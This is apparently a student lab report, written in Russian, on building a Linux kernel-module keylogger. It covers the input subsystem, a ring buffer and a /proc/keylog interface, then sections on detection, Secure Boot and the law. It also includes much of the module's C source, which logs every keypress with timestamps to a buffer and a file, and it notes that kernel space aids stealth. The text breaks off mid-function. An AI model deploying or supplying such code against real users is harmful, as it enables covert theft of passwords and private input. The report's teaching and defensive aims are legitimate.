# Keylogger — Перехват клавиатуры на уровне ядра

## **Введение**

Цель данной работы -- разработка модуля ядра Linux, который перехватывает события клавиатуры и сохраняет их в кольцевой буфер. Данные затем доступны для чтения через `/proc/keylog`. В рамках отчета будут рассмотрены теоретические аспекты работы с подсистемой ввода ядра Linux, структуры данных, используемые для обработки событий клавиатуры, а также практическая реализация keylogger.

## **Вопросы для решения (обдумайте перед реализацией)**

### **Часть 1: Input Subsystem в ядре**

#### **1\. Как ядро Linux получает события от устройств ввода (клавиатура, мышь)?**

-  **Подсистема:**\
   Ядро Linux использует **Input Subsystem** (подсистему ввода) для обработки событий от устройств ввода, таких как клавиатура и мышь. Эта подсистема абстрагирует работу с различными типами устройств, предоставляя унифицированный интерфейс для получения событий.

-  **Тип событий для клавиатуры:**\
   Для клавиатуры используется тип событий `EV_KEY`. Этот тип описывает нажатия и отпускания клавиш.

#### **2\. Какая структура данных передается при событии клавиатуры?**

-  **Структура:**\
   При возникновении события клавиатуры ядро передает структуру данных `struct input_event`.

-  **Важные поля:**

   -  `type`: Тип события (например, `EV_KEY` для клавиш).

   -  `code`: Код клавиши (например, `KEY_A` для клавиши "A").

   -  `value`: Состояние клавиши (нажата, отпущена или удерживается).

#### **3\. Как отличить нажатие клавиши от отпускания?**

-  **Значения поля** `value` **:**

   -  `value == 1`: Клавиша **нажата**.

   -  `value == 0`: Клавиша **отпущена**.

   -  `value == 2`: Клавиша **удерживается** (для клавиш, поддерживающих автоповтор).

### **Часть 2: Регистрация обработчика**

#### **4\. Какую структуру нужно заполнить для перехвата событий?**

-  **Структура:**\
   Для перехвата событий клавиатуры используется структура `struct input_handler`.

-  **Ключевые поля:**

   -  `.event`: Функция, которая вызывается при возникновении события (например, нажатие клавиши).

   -  `.connect`: Функция, вызываемая при подключении устройства ввода (например, клавиатуры).

   -  `.disconnect`: Функция, вызываемая при отключении устройства ввода.

   -  `.name`: Имя обработчика (например, `"keylogger"`).

   -  `.id_table`: Таблица идентификаторов устройств, которые обрабатываются (например, только клавиатуры).

#### **5\. Какие типы событий нужно указать в** `.evbit`**?**

-  **Бит для клавиатурных событий:**\
   Для клавиатурных событий используется бит `EV_KEY`. Этот бит указывает, что обработчик будет перехватывать события, связанные с нажатием и отпусканием клавиш.

#### **6\. Какой функцией регистрируется обработчик в ядре?**

-  **Функция регистрации:**\
   Обработчик регистрируется с помощью функции `input_register_handler()`.

-  **Функция отмены регистрации:**\
   Для отмены регистрации обработчика используется функция `input_unregister_handler()`.

#### **7\. В какой функции модуля происходит регистрация?**

-  **При загрузке модуля:**\
   Регистрация обработчика происходит в функции, указанной в макросе `module_init()`. Например:

   ```c
   static int __init keylogger_init(void) {
       return input_register_handler(&my_keyboard_handler);
   }
   ```

-  **При выгрузке модуля:**\
   Отмена регистрации обработчика происходит в функции, указанной в макросе `module_exit()`. Например:

   ```c
   static void __exit keylogger_exit(void) {
       input_unregister_handler(&my_keyboard_handler);
   }
   ```

### **Часть 3: Хранение перехваченных данных**

#### **8\. Где хранить перехваченные клавиши в модуле ядра?**

-  **Статический массив или динамическая память?**\
   Для хранения перехваченных клавиш лучше использовать **динамическую память**, так как она позволяет гибко управлять размером буфера и избегать ограничений статического массива.

-  **Функция выделения памяти в ядре:**\
   В ядре Linux для выделения памяти используется функция `kmalloc()`. Она аналогична `malloc()` в пользовательском пространстве, но работает в контексте ядра. Пример:

   ```c
   buffer = kmalloc(buffer_size, GFP_KERNEL);
   if (!buffer) {
       printk(KERN_ERR "Failed to allocate memory\n");
       return -ENOMEM;
   }
   ```

#### **9\. Какая структура данных подходит для ограниченного буфера?**

-  **Структура:**\
   Для ограниченного буфера лучше всего подходит **кольцевой буфер (ring buffer)**. Это структура данных с фиксированным размером, которая перезаписывает старые данные при переполнении.

-  **Что происходит при переполнении:**\
   При переполнении кольцевого буфера новые данные начинают перезаписывать старые данные, начиная с начала буфера. Это обеспечивает постоянный размер буфера и предотвращает неограниченное потребление памяти.

#### **10\. Как обеспечить потокобезопасность доступа к буферу?**

-  **Механизм синхронизации:**\
   Для обеспечения потокобезопасности доступа к буферу можно использовать **spinlock** или **mutex**.

-  **Почему именно этот механизм:**

   -  **Spinlock** подходит, если операции с буфером короткие и выполняются быстро. Spinlock блокирует выполнение других потоков до завершения операции, что эффективно для быстрых операций.

   -  **Mutex** лучше использовать, если операции с буфером могут занять больше времени. Mutex позволяет другим потокам переключаться на выполнение других задач, что снижает нагрузку на процессор.

   В данном случае рекомендуется использовать **spinlock**, так как операции записи в буфер обычно короткие.

#### **11\. Нужно ли конвертировать key codes в символы?**

-  **Вариант 1:** Сохранять коды клавиш (например, `KEY_A = 30`).\
   Этот вариант проще, так как коды клавиш уже предоставляются ядром через события `input_event`. Например, `KEY_A` всегда будет иметь значение `30`, независимо от раскладки клавиатуры.

-  **Вариант 2:** Сохранять ASCII символы (например, `'a'`, `'b'`).\
   Этот вариант сложнее, так как требует преобразования кодов клавиш в символы с учетом текущей раскладки клавиатуры и состояния модификаторов (Shift, Caps Lock и т.д.).

-  **Какой вариант проще:**\
   **Вариант 1** (сохранение кодов клавиш) проще в реализации, так как не требует дополнительной обработки для конвертации. Кроме того, сохранение кодов клавиш делает модуль универсальным, независимым от раскладки клавиатуры.

### **Часть 4: Чтение через /proc**

#### **12\. Как создать файл в /proc для чтения логов?**

-  **Функция создания:**\
   Для создания файла в `/proc` используется функция `proc_create()`.

   Пример:

   ```c
   static struct proc_dir_entry *proc_file;
   proc_file = proc_create("keylog", 0444, NULL, &keylog_fops);
   if (!proc_file) {
       printk(KERN_ERR "Failed to create /proc/keylog\n");
       return -ENOMEM;
   }
   ```

-  **Функция удаления:**\
   Для удаления файла из `/proc` используется функция `proc_remove()`.

   Пример:

   ```c
   proc_remove(proc_file);
   ```

#### **13\. Какой callback нужен для чтения файла?**

-  **Функция чтения:**\
   Для чтения файла требуется определить callback-функцию, которая будет вызываться при попытке чтения данных из файла. Эта функция указывается в структуре `proc_ops` (или `file_operations` для старых версий ядра).

   Пример:

   ```c
   static ssize_t keylog_read(struct file *file, char __user *ubuf, size_t count, loff_t *ppos) {
       // Логика чтения данных
   }
   ```

-  **Что она должна возвращать:**\
   Функция чтения должна возвращать количество байт, успешно скопированных в пользовательское пространство (`userspace`). Если данные уже прочитаны (например, позиция чтения больше нуля), она должна вернуть `0`.

   Пример:

   ```c
   if (*ppos > 0) // Уже прочитано
       return 0;
   
   int len = snprintf(buf, sizeof(buf), "%s", log_data);
   if (copy_to_user(ubuf, buf, len))
       return -EFAULT;
   
   *ppos = len;
   return len;
   ```

#### **14\. Как передать данные из ядра в userspace?**

-  **Функция копирования:**\
   Для безопасной передачи данных из ядра в пользовательское пространство используется функция `copy_to_user()`.

   Пример:

   ```c
   if (copy_to_user(ubuf, kernel_buffer, buffer_size))
       return -EFAULT;
   ```

-  **Проверка указателей:**\
   Перед использованием указателей `ubuf` (пользовательский буфер) необходимо убедиться, что они корректны и не являются `NULL`. Это делается внутри `copy_to_user()`, которая возвращает `0` в случае успеха и ненулевое значение в случае ошибки.

   Пример проверки:

   ```c
   if (copy_to_user(ubuf, kernel_buffer, buffer_size)) {
       printk(KERN_ERR "Failed to copy data to user space\n");
       return -EFAULT;
   }
   ```

### **Часть 5: Архитектура и реализация**

#### **15\. Почему keylogger реализован как модуль ядра, а не userspace процесс?**

-  **Преимущества kernel-space:**

   -  **Низкоуровневый доступ:** Модуль ядра имеет прямой доступ к событиям клавиатуры через подсистему ввода (Input Subsystem), что позволяет перехватывать события до того, как они попадут в пользовательское пространство.

   -  **Скрытность:** Модуль ядра труднее обнаружить, чем пользовательский процесс, так как он работает на уровне ядра и не отображается в стандартных списках процессов.

   -  **Глобальный перехват:** Модуль ядра может перехватывать события клавиатуры независимо от активного окна или приложения.

-  **Ограничения userspace:**

   -  **Ограниченный доступ:** Пользовательские процессы не могут напрямую получать события клавиатуры без использования специальных API или прав суперпользователя.

   -  **Зависимость от окружения:** Пользовательские процессы могут быть ограничены оконной системой (например, X11 или Wayland) и не смогут перехватывать события глобально.

   -  **Легкость обнаружения:** Процессы в пользовательском пространстве легко обнаруживаются с помощью стандартных инструментов (например, `ps`, `top`).

#### **16\. Какие заголовочные файлы ядра необходимы?**

-  **Для модулей:**

   ```c
   #include <linux/module.h>   // Обязательно для всех модулей
   #include <linux/kernel.h>   // Для KERN_INFO, printk
   #include <linux/init.h>     // Для макросов __init и __exit
   ```

-  **Для input subsystem:**

   ```c
   #include <linux/input.h>    // Для работы с событиями ввода
   #include <linux/interrupt.h> // Для обработки прерываний (если требуется)
   ```

-  **Для /proc:**

   ```c
   #include <linux/proc_fs.h>  // Для создания файлов в /proc
   #include <linux/uaccess.h>  // Для безопасного копирования данных между kernel и user-space
   ```

#### **17\. В каком порядке выполняются действия при загрузке/выгрузке?**

-  **При** `insmod`**:**

   1. **Регистрация обработчика событий клавиатуры:**

      -  Вызывается функция `input_register_handler()`.

   2. **Инициализация кольцевого буфера:**

      -  Выделяется память для хранения перехваченных событий (например, с помощью `kmalloc()`).

   3. **Создание файла** `/proc/keylog`**:**

      -  Вызывается функция `proc_create()` для создания интерфейса чтения логов.

   4. **Логирование успешной загрузки:**

      -  Используется `printk(KERN_INFO "Keylogger module loaded\n")`.

-  **При** `rmmod`**:**

   1. **Удаление файла** `/proc/keylog`**:**

      -  Вызывается функция `proc_remove()`.

   2. **Отмена регистрации обработчика событий клавиатуры:**

      -  Вызывается функция `input_unregister_handler()`.

   3. **Освобождение ресурсов:**

      -  Освобождается память кольцевого буфера (например, с помощью `kfree()`).

   4. **Логирование успешной выгрузки:**

      -  Используется `printk(KERN_INFO "Keylogger module unloaded\n")`.

### **Часть 6: Обнаружение и защита**

#### **18\. Как можно обнаружить такой keylogger на системе?**

-  **Команда для просмотра загруженных модулей:**\
   Для просмотра загруженных модулей ядра используется команда:

   ```bash
   lsmod
   ```

   Эта команда показывает список всех загруженных модулей. Подозрительные модули могут иметь необычные или отсутствующие описания.

-  **Где искать подозрительные** `/proc` **записи:**\
   Проверьте содержимое каталога `/proc` на наличие подозрительных файлов, таких как `/proc/keylog` или других нестандартных записей. Например:

   ```bash
   ls -l /proc | grep suspicious_file
   ```

-  **Как проверить input handlers:**\
   Для проверки зарегистрированных обработчиков ввода (input handlers) можно использовать:

   ```bash
   cat /proc/bus/input/handlers
   ```

   Это покажет список всех обработчиков событий ввода. Подозрительные обработчики могут быть связаны с keylogger'ом.

#### **19\. Как защититься от kernel keylogger'ов?**

-  **На уровне загрузки ядра:**\
   Настройте безопасную загрузку ядра с использованием Secure Boot. Secure Boot предотвращает загрузку неподписанных модулей ядра, что затрудняет внедрение keylogger'ов.

-  **Проверка целостности:**\
   Используйте инструменты для проверки целостности ядра, такие как:

   -  `rpm -Va` (для RPM-based дистрибутивов, например, CentOS/RHEL).

   -  `debsums` (для DEB-based дистрибутивов, например, Ubuntu/Debian). Эти утилиты проверяют хэши файлов ядра и системных библиотек на предмет изменений.

-  **Мониторинг загрузки модулей:**\
   Включите аудит загрузки модулей с помощью `auditd`. Например:

   ```bash
   sudo auditctl -w /sbin/insmod -p x -k module_loading
   sudo auditctl -w /sbin/rmmod -p x -k module_unloading
   ```

   Это позволит отслеживать все попытки загрузки или выгрузки модулей.

#### **20\. Этические и юридические аспекты**

-  **В каких случаях использование keylogger легально?**\
   Использование keylogger'ов может быть законным только в следующих случаях:

   -  С явного согласия пользователя (например, для мониторинга производительности сотрудников или тестирования программного обеспечения).

   -  В рамках судебного разрешения (например, при расследовании киберпреступлений).

   -  Для образовательных целей в изолированных средах.

-  **Какие законы нарушаются при несанкционированном использовании?**\
   Неавторизованное использование keylogger'ов может привести к нарушению следующих законов:

   -  Законы о защите личной жизни (например, GDPR в ЕС).

   -  Законы о компьютерных преступлениях (например, Computer Fraud and Abuse Act в США).

   -  Местные законы о кибербезопасности.

-  **Как применить эти знания для защиты систем?**\
   Эти знания можно использовать для:

   -  Разработки механизмов обнаружения keylogger'ов.

   -  Создания политик безопасности, запрещающих загрузку неподписанных модулей.

   -  Обучения пользователей основам кибербезопасности и методам защиты от шпионского ПО.

## **Раздел: Код и его описание**

### **1\. Общая структура модуля**

Модуль представляет собой keylogger, который перехватывает события клавиш и кнопок мыши через подсистему `input`, записывает их в кольцевой буфер, предоставляет доступ к данным через `/proc/keylog` и сохраняет логи в файл. Модуль использует рабочие очереди для асинхронной записи данных в файл, что минимизирует задержки при обработке событий.

### **2\. Основные функции модуля**

#### **Инициализация и выгрузка**

-  **Функция** `keylogger_init`**:**

   -  Инициализирует модуль, выделяет память для кольцевого буфера, открывает лог-файл, создает рабочую очередь для записи в файл, регистрирует обработчик событий и создает файл `/proc/keylog`.

   -  Записывает сообщение о старте модуля с временной меткой.

-  **Функция** `keylogger_exit`**:**

   -  Останавливает обработку новых событий, удаляет файл `/proc/keylog`, отменяет регистрацию обработчика событий, завершает все отложенные работы в рабочей очереди, записывает сообщение о завершении работы и освобождает все ресурсы.

#### **Обработка событий**

-  **Функция** `keylogger_event`**:**

   -  Обрабатывает события типа `EV_KEY` (нажатие/отпускание клавиш).

   -  Преобразует коды клавиш в человекочитаемые названия с помощью функции `get_key_name`.

   -  Добавляет временную метку к каждому событию.

   -  Записывает данные в кольцевой буфер.

   -  Создает отложенную работу для записи в файл через рабочую очередь.

#### **Запись в файл**

-  **Функция** `log_work_fn`**:**

   -  Выполняет запись данных в лог-файл с использованием `kernel_write`.

   -  Используется для асинхронной записи через рабочую очередь.

-  **Рабочая очередь:**

   -  Создается с помощью `create_singlethread_workqueue`.

   -  Обеспечивает безопасную асинхронную запись в файл без блокировки основного потока обработки событий.

#### **Чтение из** `proc/keylog`

-  **Функция** `keylog_read`**:**

   -  Читает данные из кольцевого буфера.

   -  Копирует данные в пользовательское пространство с помощью `copy_to_user`.

   -  Обрабатывает случаи переполнения буфера (старые данные затираются новыми).

#### **Кольцевой буфер**

-  **Функция** `rb_write`**:**

   -  Записывает данные в кольцевой буфер с защитой от переполнения.

   -  Если буфер переполняется, старые данные затираются новыми.

#### **Временные метки**

-  Временные метки добавляются к каждому событию с использованием функции `ktime_get_real_ts64` и преобразования времени в формат `YYYY-MM-DD HH:MM:SS`.

#### **Имена клавиш**

-  Функция `get_key_name` преобразует коды клавиш в удобные для чтения названия:

   -  Стандартные клавиши (например, "Enter", "Space").

   -  Кнопки мыши (например, "MouseLeft", "MouseRight").

   -  Специальные клавиши (например, "VolumeUp", "BrightnessDown").

   -  Для неизвестных кодов формируется строка вида "Key_XXX".

### **3\. Исходный код модуля**

```
#include <linux/module.h>       // Обязательно для всех модулей
#include <linux/kernel.h>       // Для printk()
#include <linux/init.h>         // Для макросов __init и __exit
#include <linux/input.h>        // Для работы с input subsystem
#include <linux/proc_fs.h>      // Для работы с /proc
#include <linux/uaccess.h>      // Для copy_to_user()
#include <linux/slab.h>         // Для kmalloc() и kfree()
#include <linux/spinlock.h>     // Для spinlock
#include <linux/types.h>        // Для стандартных типов
#include <linux/fs.h>           // Для работы с файловой системой
#include <linux/file.h>         // Для filp_open, kernel_write
#include <linux/err.h>          // Для IS_ERR
#include <linux/workqueue.h>    // Для рабочих очередей
#include <linux/time.h>         // Для работы со временем
#include <linux/rtc.h>          // Для преобразования времени
#include <linux/delay.h>        // Для msleep()

#define PROC_NAME "keylog"
#define DEFAULT_BUFFER_SIZE 8192  // Увеличиваем для длинных строк

// Путь к лог-файлу
#define LOGFILE_PATH "/home/alexfresh-1/практика_кейлоггер/gr11subA/Наркевич_Алексей/logs/keylogger.log"

// Глобальные переменные
static struct proc_dir_entry *proc_file;   // Файл /proc/keylog
static char *ring_buffer;                  // Кольцевой буфер для хранения событий
static size_t buffer_size = DEFAULT_BUFFER_SIZE;
static size_t head = 0;                    // Позиция записи в буфер
static size_t tail = 0;                    // Позиция чтения из буфера
static DEFINE_SPINLOCK(buffer_lock);       // Синхронизация доступа к буферу

// Указатель на открытый лог-файл
static struct file *log_file = NULL;

// Рабочая очередь для отложенной записи в файл
static struct workqueue_struct *log_workqueue;

// Структура для отложенной работы записи в файл
struct log_work {
    struct work_struct work;
    char data[256];  // Увеличиваем для временной метки и названия клавиши
    size_t len;
};

// Время запуска модуля
static struct timespec64 module_start_time;

// Флаг активности модуля
static bool module_active = false;
static DEFINE_SPINLOCK(active_lock);

// Прототипы функций
static ssize_t keylog_read(struct file *file, char __user *ubuf, size_t count, loff_t *ppos);
static void log_work_fn(struct work_struct *work);
static void log_start_message(void);
static void log_stop_message(void);
static const char* get_key_name(unsigned int code);

// Операции для /proc/keylog
static const struct proc_ops keylog_fops = {
    .proc_read = keylog_read,
};

// Таблица идентификаторов устройств (фильтрация только клавиатур)
static const struct input_device_id keylogger_ids[] = {
    {
        .flags = INPUT_DEVICE_ID_MATCH_EVBIT,
        .evbit = { BIT_MASK(EV_KEY) }, // Устройства, поддерживающие события клавиш
    },
    { }, // Завершающий элемент
};
MODULE_DEVICE_TABLE(input, keylogger_ids);

// --- Функция получения имени клавиши ---
static const char* get_key_name(unsigned int code) {
    // Таблица соответствия кодов клавиш их именам
    static struct {
        unsigned int code;
        const char *name;
    } key_names[] = {
        // Клавиши клавиатуры
        { KEY_ESC, "Esc" },
        { KEY_1, "1" },
        { KEY_2, "2" },
        { KEY_3, "3" },
        { KEY_4, "4" },
        { KEY_5, "5" },
        { KEY_6, "6" },
        { KEY_7, "7" },
        { KEY_8, "8" },
        { KEY_9, "9" },
        { KEY_0, "0" },
        { KEY_MINUS, "-" },
        { KEY_EQUAL, "=" },
        { KEY_BACKSPACE, "Backspace" },
        { KEY_TAB, "Tab" },
        { KEY_Q, "Q" },
        { KEY_W, "W" },
        { KEY_E, "E" },
        { KEY_R, "R" },
        { KEY_T, "T" },
        { KEY_Y, "Y" },
        { KEY_U, "U" },
        { KEY_I, "I" },
        { KEY_O, "O" },
        { KEY_P, "P" },
        { KEY_LEFTBRACE, "[" },
        { KEY_RIGHTBRACE, "]" },
        { KEY_ENTER, "Enter" },
        { KEY_LEFTCTRL, "LeftCtrl" },
        { KEY_A, "A" },
        { KEY_S, "S" },
        { KEY_D, "D" },
        { KEY_F, "F" },
        { KEY_G, "G" },
        { KEY_H, "H" },
        { KEY_J, "J" },
        { KEY_K, "K" },
        { KEY_L, "L" },
        { KEY_SEMICOLON, ";" },
        { KEY_APOSTROPHE, "'" },
        { KEY_GRAVE, "`" },
        { KEY_LEFTSHIFT, "LeftShift" },
        { KEY_BACKSLASH, "\\" },
        { KEY_Z, "Z" },
        { KEY_X, "X" },
        { KEY_C, "C" },
        { KEY_V, "V" },
        { KEY_B, "B" },
        { KEY_N, "N" },
        { KEY_M, "M" },
        { KEY_COMMA, "," },
        { KEY_DOT, "." },
        { KEY_SLASH, "/" },
        { KEY_RIGHTSHIFT, "RightShift" },
        { KEY_KPASTERISK, "*" },
        { KEY_LEFTALT, "LeftAlt" },
        { KEY_SPACE, "Space" },
        { KEY_CAPSLOCK, "CapsLock" },
        { KEY_F1, "F1" },
        { KEY_F2, "F2" },
        { KEY_F3, "F3" },
        { KEY_F4, "F4" },
        { KEY_F5, "F5" },
        { KEY_F6, "F6" },
        { KEY_F7, "F7" },
        { KEY_F8, "F8" },
        { KEY_F9, "F9" },
        { KEY_F10, "F10" },
        { KEY_NUMLOCK, "NumLock" },
        { KEY_SCROLLLOCK, "ScrollLock" },
        { KEY_KP7, "KP7" },
        { KEY_KP8, "KP8" },
        { KEY_KP9, "KP9" },
        { KEY_KPMINUS, "KP-" },
        { KEY_KP4, "KP4" },
        { KEY_KP5, "KP5" },
        { KEY_KP6, "KP6" },
        { KEY_KPPLUS, "KP+" },
        { KEY_KP1, "KP1" },
        { KEY_KP2, "KP2" },
        { KEY_KP3, "KP3" },
        { KEY_KP0, "KP0" },
        { KEY_KPDOT, "KP." },
        { KEY_F11, "F11" },
        { KEY_F12, "F12" },
        { KEY_KPENTER, "KPEnter" },
        { KEY_RIGHTCTRL, "RightCtrl" },
        { KEY_KPSLASH, "KP/" },
        { KEY_SYSRQ, "SysRq" },
        { KEY_RIGHTALT, "RightAlt" },
        { KEY_HOME, "Home" },
        { KEY_UP, "Up" },
        { KEY_PAGEUP, "PageUp" },
        { KEY_LEFT, "Left" },
        { KEY_RIGHT, "Right" },
        { KEY_END, "End" },
        { KEY_DOWN, "Down" },
        { KEY_PAGEDOWN, "PageDown" },
        { KEY_INSERT, "Insert" },
        { KEY_DELETE, "Delete" },
        { KEY_LEFTMETA, "LeftMeta" },
        { KEY_RIGHTMETA, "RightMeta" },
        { KEY_COMPOSE, "Compose" },
        { KEY_POWER, "Power" },
        { KEY_SLEEP, "Sleep" },
        { KEY_WAKEUP, "WakeUp" },
        { KEY_PLAYPAUSE, "PlayPause" },
        { KEY_STOPCD, "Stop" },
        { KEY_PREVIOUSSONG, "PrevTrack" },
        { KEY_NEXTSONG, "NextTrack" },
        { KEY_MUTE, "Mute" },
        { KEY_VOLUMEUP, "VolumeUp" },
        { KEY_VOLUMEDOWN, "VolumeDown" },
        { KEY_COFFEE, "Sleep" },  // Клавиша сна/гибернации
        { KEY_CALC, "Calculator" },
        { KEY_FILE, "MyComputer" },
        { KEY_WWW, "WWW" },
        { KEY_MAIL, "Mail" },
        { KEY_SEARCH, "Search" },
        { KEY_BRIGHTNESSDOWN, "BrightnessDown" },
        { KEY_BRIGHTNESSUP, "BrightnessUp" },
        { KEY_MEDIA, "Media" },
        { KEY_SWITCHVIDEOMODE, "SwitchVideo" },
        { KEY_KBDILLUMTOGGLE, "KbdBacklightToggle" },
        { KEY_KBDILLUMDOWN, "KbdBacklightDown" },
        { KEY_KBDILLUMUP, "KbdBacklightUp" },
        { KEY_F13, "F13" },
        { KEY_F14, "F14" },
        { KEY_F15, "F15" },
        { KEY_F16, "F16" },
        { KEY_F17, "F17" },
        { KEY_F18, "F18" },
        { KEY_F19, "F19" },
        { KEY_F20, "F20" },
        { KEY_F21, "F21" },
        { KEY_F22, "F22" },
        { KEY_F23, "F23" },
        { KEY_F24, "F24" },
        
        // Кнопки мыши (ваши коды)
        { BTN_LEFT, "MouseLeft" },      // 0x110 = 272
        { BTN_RIGHT, "MouseRight" },    // 0x111 = 273
        { BTN_MIDDLE, "MouseMiddle" },  // 0x112 = 274
        
        // Дополнительные кнопки мыши
        { BTN_SIDE, "MouseSide" },      // 0x113 = 275
        { BTN_EXTRA, "MouseExtra" },    // 0x114 = 276
        { BTN_FORWARD, "MouseForward" },// 0x115 = 277
        { BTN_BACK, "MouseBack" },      // 0x116 = 278
        { BTN_TASK, "MouseTask" },      // 0x117 = 279
        
        // Колесо мыши (ось, не кнопка, но на всякий случай)
        { BTN_GEAR_DOWN, "WheelDown" }, // 0x150 = 336
        { BTN_GEAR_UP, "WheelUp" },     // 0x151 = 337
        
        // Игровые/джойстик кнопки (могут быть на некоторых мышках)
        { BTN_TRIGGER, "Trigger" },
        { BTN_THUMB, "Thumb" },
        { BTN_THUMB2, "Thumb2" },
        { BTN_TOP, "Top" },
        { BTN_TOP2, "Top2" },
        { BTN_PINKIE, "Pinkie" },
        { BTN_BASE, "Base" },
        { BTN_BASE2, "Base2" },
        { BTN_BASE3, "Base3" },
        { BTN_BASE4, "Base4" },
        { BTN_BASE5, "Base5" },
        { BTN_BASE6, "Base6" },
        { BTN_DEAD, "BtnDead" },
        
        // Сенсорные жесты (для тачпадов)
        { BTN_TOUCH, "Touch" },
        { BTN_STYLUS, "Stylus" },
        { BTN_STYLUS2, "Stylus2" },
        { BTN_TOOL_FINGER, "ToolFinger" },
        { BTN_TOOL_PEN, "ToolPen" },
        { BTN_TOOL_RUBBER, "ToolRubber" },
        { BTN_TOOL_BRUSH, "ToolBrush" },
        { BTN_TOOL_PENCIL, "ToolPencil" },
        { BTN_TOOL_AIRBRUSH, "ToolAirbrush" },
        { BTN_TOOL_MOUSE, "ToolMouse" },
        { BTN_TOOL_LENS, "ToolLens" },
        { BTN_TOOL_QUINTTAP, "ToolQuintTap" },
        { BTN_TOUCH, "Touch" },
        { BTN_STYLUS, "Stylus" },
        { BTN_STYLUS2, "Stylus2" },
    };
    
    // Линейный поиск по таблице
    for (size_t i = 0; i < ARRAY_SIZE(key_names); i++) {
        if (key_names[i].code == code) {
            return key_names[i].name;
        }
    }
    
    // Если не нашли в таблице, проверяем специальные диапазоны
    if (code >= BTN_MISC && code < BTN_MOUSE) {
        // BTN_MISC (0x100) to BTN_MOUSE (0x110)
        static char misc_buf[32];
        snprintf(misc_buf, sizeof(misc_buf), "BtnMisc_%u", code - BTN_MISC);
        return misc_buf;
    } else if (code >= BTN_JOYSTICK && code < BTN_GAMEPAD) {
        // Кнопки джойстика
        static char joy_buf[32];
        snprintf(joy_buf, sizeof(joy_buf), "JoyBtn_%u", code - BTN_JOYSTICK);
        return joy_buf;
    } else if (code >= BTN_GAMEPAD && code < BTN_DIGI) {
        // Кнопки геймпада
        static char gamepad_buf[32];
        snprintf(gamepad_buf, sizeof(gamepad_buf), "Gamepad_%u", code - BTN_GAMEPAD);
        return gamepad_buf;
    } else if (code >= BTN_DIGI && code < BTN_WHEEL) {
        // Цифровые кнопки (стилусы и т.д.)
        static char digi_buf[32];
        snprintf(digi_buf, sizeof(digi_buf), "DigiBtn_%u", code - BTN_DIGI);
        return digi_buf;
    } else if (code >= BTN_WHEEL && code < BTN_TRIGGER_HAPPY) {
        // Колеса
        static char wheel_buf[32];
        snprintf(wheel_buf, sizeof(wheel_buf), "Wheel_%u", code - BTN_WHEEL);
        return wheel_buf;
    } else if (code >= BTN_TRIGGER_HAPPY && code < BTN_TRIGGER_HAPPY + 40) {
        // "Счастливые" триггеры
        static char happy_buf[32];
        snprintf(happy_buf, sizeof(happy_buf), "Happy_%u", code - BTN_TRIGGER_HAPPY);
        return happy_buf;
    }
    
    // Если не нашли в таблице и не в спец.диапазонах, формируем строку "Key_XXX"
    static char unknown_buf[32];
    snprintf(unknown_buf, sizeof(unknown_buf), "Key_%u", code);
    return unknown_buf;
}

// --- Функция записи строки в кольцевой буфер ---
// Записывает данные в кольцевой буфер с защитой от переполнения.
static void rb_write(const char *data, size_t len) {
    unsigned long flags;
    int i;

    spin_lock_irqsave(&buffer_lock, flags);

    for (i = 0; i < len; ++i) {
        ring_buffer[head] = data[i];
        head = (head + 1) % buffer_size;

        // Если буфер переполнился, двигаем tail (старые данные будут затерты)
        if (head == tail) {
            tail = (tail + 1) % buffer_size;
        }
    }

    spin_unlock_irqrestore(&buffer_lock, flags);
}

// --- Функция записи строки в лог-файл (в контексте рабочей очереди) ---
static void log_work_fn(struct work_struct *work) {
    struct log_work *lwork = container_of(work, struct log_work, work);
    loff_t pos = 0;
    
    if (log_file && lwork->len > 0) {
        kernel_write(log_file, lwork->data, lwork->len, &pos);
    }
    
    kfree(lwork);
}

// --- Функция для записи сообщения о старте/стопе ---
static void log_session_message(const char *message, struct timespec64 *ts) {
    char tmp[256];
    struct tm tm_time;
    int len;
    struct log_work *work;
    
    // Преобразуем время в читаемый формат
    time64_to_tm(ts->tv_sec, 0, &tm_time);
    
    // Формируем сообщение - используем %ld для long int
    len = snprintf(tmp, sizeof(tmp), "\n=== %s at %04ld-%02ld-%02ld %02ld:%02ld:%02ld ===\n",
                   message,
                   (long)tm_time.tm_year + 1900L, 
                   (long)tm_time.tm_mon + 1L, 
                   (long)tm_time.tm_mday,
                   (long)tm_time.tm_hour, 
                   (long)tm_time.tm_min, 
                   (long)tm_time.tm_sec);
    
    if (len <= 0)
        return;
    
    // Записываем в кольцевой буфер
    rb_write(tmp, len);
    
    // Отправляем в файл через рабочую очередь
    work = kmalloc(sizeof(*work), GFP_KERNEL);
    if (!work) {
        printk(KERN_WARNING "Keylogger: Не удалось выделить память для записи сессии\n");
        return;
    }
    
    INIT_WORK(&work->work, log_work_fn);
    memcpy(work->data, tmp, len);
    work->len = len;
    
    if (log_workqueue) {
        queue_work(log_workqueue, &work->work);
    } else {
        kfree(work);
    }
}

// --- Сообщение о старте модуля ---
static void log_start_message(void) {
    struct timespec64 ts;
    ktime_get_real_ts64(&ts);
    memcpy(&module_start_time, &ts, sizeof(ts));
    log_session_message("Keylogger STARTED", &ts);
}

// --- Сообщение о завершении модуля ---
static void log_stop_message(void) {
    struct timespec64 ts;
    ktime_get_real_ts64(&ts);
    log_session_message("Keylogger STOPPED", &ts);
}

// --- Функция обработки событий клавиатуры ---
// При каждом событии EV_KEY записываем строку с временной меткой и именем клавиши
static void keylogger_event(struct input_handle *handle, unsigned int type,
                            unsigned int code, int value) {
    unsigned long flags;
    char tmp[256];  // Увеличиваем буфер для временной метки и названия клавиши
    int len;
    struct log_work *work;
    struct timespec64 ts;
    struct tm tm_time;
    const char *key_name;

    // Обрабатываем только события клавиш (нажатие/отпускание)
    if (type != EV_KEY)
        return;

    // value: 1 - нажатие, 0 - отпускание, 2 - повтор
    if (value != 0 && value != 1 && value != 2)
        return;

    // Проверяем активен ли модуль
    spin_lock_irqsave(&active_lock, flags);
    if (!module_active) {
        spin_unlock_irqrestore(&active_lock, flags);
        return;
    }
    spin_unlock_irqrestore(&active_lock, flags);

    // Получаем текущее время
    ktime_get_real_ts64(&ts);
    
    // Преобразуем в читаемый формат (локальное время)
    time64_to_tm(ts.tv_sec, 0, &tm_time);
    
    // Получаем имя клавиши
    key_name = get_key_name(code);

    // Формируем текст записи с временной меткой и именем клавиши
    len = snprintf(tmp, sizeof(tmp), "[%04ld-%02ld-%02ld %02ld:%02ld:%02ld] Key %u (%s): %s\n",
                   (long)tm_time.tm_year + 1900L,
                   (long)tm_time.tm_mon + 1L,
                   (long)tm_time.tm_mday,
                   (long)tm_time.tm_hour,
                   (long)tm_time.tm_min,
                   (long)tm_time.tm_sec,
                   code,
                   key_name,
